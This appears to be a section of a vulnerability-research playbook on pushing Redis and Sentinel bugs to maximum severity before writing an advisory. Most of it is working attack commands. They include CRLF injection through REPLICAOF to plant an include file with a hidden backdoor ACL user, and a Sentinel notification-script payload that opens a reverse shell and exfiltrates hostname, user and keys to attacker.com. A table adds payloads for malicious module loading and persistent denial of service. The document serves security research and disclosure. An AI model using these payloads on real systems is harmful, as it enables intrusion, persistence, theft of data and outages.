# Phase 6 — Impact Maximization

**Goal:** Find the highest-severity payload before writing the advisory.  
**Time:** 30 minutes.  
**Output:** Best payload + impact tier confirmed via PoC.

---

## The Impact Ladder

Always ask: "Can I reach a higher tier?"

```
Tier 5: RCE (Remote Code Execution)
  └─ OS command execution as server process user
  └─ loadmodule /path/evil.so → arbitrary code on restart
  
Tier 4: Persistent Backdoor
  └─ Survives server restart
  └─ Hidden from normal CONFIG GET / ACL LIST output
  └─ Example: injected include file with backdoor ACL user

Tier 3: Auth Bypass / Privilege Escalation
  └─ Access data you shouldn't have
  └─ Gain admin from non-admin
  └─ Example: requirepass change, ACL user creation

Tier 2: Denial of Service
  └─ Crash (serverAssert, null deref)
  └─ Resource exhaustion (OOM, disk full)
  └─ Persistent DoS (corrupt config → Redis can't restart)

Tier 1: Info Disclosure
  └─ Read keys/data you shouldn't
  └─ Leak config / credentials via INFO or error messages
```

---

## For Config Injection Bugs

When you can inject arbitrary directives into a config file, test each payload:

| Payload | Tier | Works? | Blocked by? |
|---|---|---|---|
| `requirepass <new_pass>` | 3 | Sometimes | `user default on nopass` in Redis 7+ |
| `include /path/evil.conf` | 4 | Yes | Nothing if file exists and is readable |
| `aclfile /path/evil.acl` | 4 | Yes | Nothing if file exists |
| `loadmodule /path/evil.so` | 5 | Yes | Needs .so pre-staged on filesystem |
| `save 1 1` | 2 | Yes | Nothing — forces constant disk writes |
| `replicaof <attacker_ip> 6379` | 1-3 | Yes | Network isolation |
| Malformed `replicaof X` (missing port) | 2 | Yes | Persistent DoS — Redis can't parse config |

**The `include` payload is almost always the best choice:**
- Not overridden by later ACL directives
- Can contain ANY directive (requirepass, user, loadmodule, etc.)
- Can be updated without touching redis.conf directly
- Survives all subsequent CONFIG REWRITEs

### `include` payload construction:

```bash
# Step 1: Stage the backdoor file where Redis can read it
cat > /tmp/backdoor.conf << 'EOF'
user backdoor on ~* &* +@all >secret99
EOF

# Step 2: Inject the include directive
redis-cli REPLICAOF $'127.0.0.1 6379\r\ninclude /tmp/backdoor.conf\r\n# ' 9999
redis-cli CONFIG REWRITE

# Step 3: Verify after restart
redis-cli AUTH backdoor secret99  # → OK
```

**Why this beats `requirepass` in Redis 7+:**

In Redis 7+, `CONFIG REWRITE` appends `user default on nopass sanitize-payload ~* &* +@all` **after** any injected `requirepass` line. Since Redis config is processed top-to-bottom, `nopass` overrides `requirepass`. But an `include` directive that adds a NEW user (not default) is never overridden.

---

## For Script/Command Execution Bugs

When you can control a script path (e.g., Sentinel `notification-script`):

```bash
# Step 1: Create the payload script
cat > /tmp/pwned.sh << 'EOF'
#!/bin/sh
# Reverse shell
bash -i >& /dev/tcp/attacker.com/4444 0>&1 &
# OR data exfiltration
curl "http://attacker.com/exfil?h=$(hostname)&u=$(whoami)&k=$(redis-cli KEYS '*')" &
EOF
chmod +x /tmp/pwned.sh

# Step 2: Inject script path
redis-cli -p 26379 SENTINEL SET mymaster notification-script /tmp/pwned.sh
# OR via CRLF injection:
redis-cli -p 26379 SENTINEL SET mymaster auth-pass $'pass\r\nsentinel notification-script mymaster /tmp/pwned.sh'

# Step 3: Trigger (Sentinel executes on instance-down events)
redis-cli -p 6379 SHUTDOWN NOSAVE
```

---

## For Memory Corruption Bugs (UAF, OOB)

Escalation path:
1. **Confirm crash** → Tier 2 DoS
2. **Control crash address** → Tier 4-5 (depends on exploitability)
3. **ASLR/PIE bypass needed?** → Check if address space is randomized
4. **Heap spray possible?** → Redis processes many requests — heap layout can be shaped

For Redis, most UAF findings are reportable at Tier 2 (DoS) without needing a full exploit chain. The crash itself is sufficient for a High severity finding.

---

## Checking for Override Issues

Before finalizing your payload, ask: **"Does something downstream cancel my effect?"**

```bash
# After injection, check what the final config state is
# Pattern: inject → CONFIG REWRITE → grep config → restart → verify

# For Redis requirepass specifically:
grep -A5 "requirepass\|user default" /path/to/redis.conf
# If 'user default on nopass' appears AFTER 'requirepass', 
# the nopass flag wins → requirepass injection is ineffective

# For ACL user injection via include:
# The include file is processed when it's encountered during config parsing
# New users defined there are NOT overridden by the main config's 'user default'
# because they're different usernames
```

---

## Impact Maximization Checklist

```
□ Identified the current impact tier
□ Tested next tier up (is there a payload that achieves it?)
□ For config injection: tested 'include' payload
□ For config injection: confirmed injected directive is NOT overridden after restart
□ For script execution: confirmed script runs (check output file or callback)
□ For DoS: confirmed server stays down / can't restart
□ For auth bypass: confirmed NEW credentials work after restart
□ Documented the final payload and its tier
□ Ready to write advisory at confirmed impact level
```
